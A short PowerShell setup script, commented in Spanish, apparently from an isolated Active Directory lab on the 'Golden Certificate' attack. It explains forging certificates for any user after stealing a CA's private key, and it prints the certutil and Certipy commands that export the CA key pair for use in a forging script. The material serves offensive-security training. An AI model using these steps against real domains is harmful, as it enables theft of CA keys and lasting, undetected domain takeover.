#requires -RunAsAdministrator
# === EJECUTAR EN: DC/CA con AD CS (como Domain Admin) ===
# Golden Certificate: NO es una mala config, es PERSISTENCIA tras comprometer la CA. Si robas
# la CLAVE PRIVADA de la CA raiz/empresa, puedes FORJAR offline certificados validos para
# CUALQUIER usuario (incl. Domain Admins) y autenticarte por PKINIT -> control persistente
# que sobrevive a cambios de contrasena (solo se corta renovando la CA). Lab AISLADO.
$ErrorActionPreference='Stop'
Write-Host "[i] Requiere AD CS (Enterprise CA) instalado y ser DA/admin de la CA." -ForegroundColor Yellow
Write-Host "[i] El 'setup' real es comprometer la CA; aqui solo se documenta el robo de la clave." -ForegroundColor Yellow
Write-Host "[i] Exportar el par certificado+clave de la CA (en el servidor de la CA):" -ForegroundColor Yellow
Write-Host "      certutil -backupKey C:\ca-backup     (pide pass; genera el .pfx de la CA)" -ForegroundColor Gray
Write-Host "      o con Certipy desde Kali:  certipy ca -backup -ca <NombreCA> -u DA@dom -p pass -dc-ip <DC>" -ForegroundColor Gray
Write-Host "[i] Con el .pfx de la CA, pasa a exploit.sh para forjar certificados a voluntad." -ForegroundColor Yellow
